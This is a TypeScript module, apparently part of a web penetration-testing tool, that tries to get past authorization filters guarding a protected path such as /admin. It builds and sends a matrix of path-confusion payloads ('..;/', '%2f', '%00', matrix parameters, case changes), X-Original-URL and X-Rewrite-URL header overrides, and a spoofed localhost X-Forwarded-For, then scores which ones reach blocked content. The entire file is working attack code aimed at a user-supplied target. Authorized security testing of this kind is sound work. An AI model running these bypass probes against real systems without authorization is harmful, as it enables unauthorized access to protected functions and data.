import { request, type FetchResult } from "../core/http.js";
import { charSimilarity, normalizeBody } from "../core/text.js";
import { judge } from "../core/verdict.js";
import { writeJson } from "../core/artifacts.js";

/** Authorization-filter path confusion: front proxies (nginx/Apache) and the
 *  app container disagree about the normalized path, so the filter guards
 *  /admin while the app still routes the request. Matrix of dot-segments,
 *  matrix params, double slashes, encoded separators, NUL, case and
 *  X-Original-URL/X-Rewrite-URL headers. Calibrated against soft-404 and the
 *  real login response, so a hit means "content the filter should have
 *  blocked" — not just a non-redirect. */

export interface PathBypassInput {
  /** Protected path (the one that answers 302/401/403 without a session). */
  readonly protectedUrl: string;
  readonly outputRoot: string;
  readonly cookie?: string;
  readonly headers?: Record<string, string>;
  readonly proxy?: string;
  readonly timeoutMs?: number;
}

export type PathVerdict = "bypassed" | "probably" | "blocked" | "soft-404" | "unchanged";

export interface PathVariant {
  readonly name: string;
  readonly request: string;
  readonly status: number;
  readonly bytes: number;
  readonly similarityToDenied: number;
  readonly verdict: PathVerdict;
  readonly evidence: string;
}

export interface PathBypassResult {
  readonly denied: { status: number; bytes: number };
  readonly variants: PathVariant[];
  readonly bypassed: PathVariant[];
  readonly artifacts: { path: string; bytes: number }[];
}


const variantsFor = (path: string): { name: string; path: string; headers?: Record<string, string> }[] => {
  const p = path.startsWith("/") ? path : `/${path}`;
  return [
    { name: "trailing-slash", path: `${p}/` },
    { name: "dot-suffix", path: `${p}/.` },
    { name: "double-slash", path: `${p}//` },
    { name: "leading-double-slash", path: `/${p}` },
    { name: "dot-prefix", path: `/./${p.replace(/^\//, "")}` },
    { name: "matrix-suffix", path: `${p};` },
    { name: "matrix-jssession", path: `${p};jsessionid=x` },
    { name: "dotdot-semicolon", path: `${p}/..;/${p.replace(/^\//, "")}` },
    { name: "semicolon-prefix", path: `/;${p}` },
    { name: "encoded-slash", path: `${p}%2f` },
    { name: "encoded-dot-prefix", path: `/%2e${p}` },
    { name: "double-encoded-dot", path: `${p}%252e` },
    { name: "dotdot-suffix", path: `${p}..;/` },
    { name: "upper-case", path: p.toUpperCase() },
    { name: "null-suffix", path: `${p}%00` },
    { name: "encoded-dotdot", path: `${p}/..%2f${p.replace(/^\//, "")}` },
    { name: "header-x-original-url", path: p, headers: { "x-original-url": p } },
    { name: "header-x-rewrite-url", path: p, headers: { "x-rewrite-url": p } },
    { name: "header-x-forwarded-prefix", path: p, headers: { "x-forwarded-prefix": p } },
    { name: "header-localhost-xff", path: p, headers: { "x-forwarded-for": "127.0.0.1", "x-real-ip": "127.0.0.1" } },
  ];
};

export const probePathBypass = async (input: PathBypassInput): Promise<PathBypassResult> => {
  const target = new URL(input.protectedUrl);
  const origin = target.origin;
  const path = `${target.pathname}${target.search}`;
  const get = (url: string, headers?: Record<string, string>) => request(url, { headers: { ...(input.headers ?? {}), ...(headers ?? {}) }, proxy: input.proxy, timeoutMs: input.timeoutMs ?? 10_000, maxBytes: 512 * 1024, identity: { kind: "cookie", value: input.cookie } as const });

  const denied = await get(input.protectedUrl);
  const soft = await request(`${origin}/velric-soft404-${Date.now().toString(36)}`, { mode: "fetch", proxy: input.proxy, timeoutMs: input.timeoutMs ?? 10_000, maxBytes: 256 * 1024 });
  const variants: PathVariant[] = [];
  for (const variant of variantsFor(path)) {
    const r = await get(`${origin}${variant.path}`, variant.headers).catch(() => null);
    if (!r) continue;
    // One judgment: login walls, soft-404, WAF pages, shells and denials are decided in core/verdict.
    const j = judge({ denied, soft, unchanged: denied }, { ...r, url: `${origin}${variant.path}` }, { requestedPath: target.pathname });
    let verdict: PathVerdict;
    let evidence: string;
    const simDenied = denied.body ? charSimilarity(normalizeBody(r.body), normalizeBody(denied.body)) : 0;
    if (j.kind === "hit") { verdict = "bypassed"; evidence = j.evidence; }
    else if (j.reason === "login-page" || j.reason === "ambiguous") { verdict = "probably"; evidence = j.evidence; }
    else if (j.reason === "soft-404") { verdict = "soft-404"; evidence = j.evidence; }
    else if (j.reason === "same-as-baseline" || (j.reason === "denied" && simDenied >= 0.98)) { verdict = "unchanged"; evidence = j.evidence; }
    else { verdict = "blocked"; evidence = j.evidence; }
    variants.push({ name: variant.name, request: variant.headers ? `${variant.path} + ${Object.keys(variant.headers).join(",")}` : variant.path, status: r.status, bytes: r.bytes, similarityToDenied: Number(simDenied.toFixed(3)), verdict, evidence });
  }
  const bypassed = variants.filter((v) => v.verdict === "bypassed");
  const artifact = await writeJson(input.outputRoot, "path_auth_bypass.json", { protectedUrl: input.protectedUrl, denied: { status: denied.status, bytes: denied.bytes }, soft404: { status: soft.status, bytes: soft.bytes }, variants, bypassed });
  return { denied: { status: denied.status, bytes: denied.bytes }, variants, bypassed, artifacts: [artifact] };
};
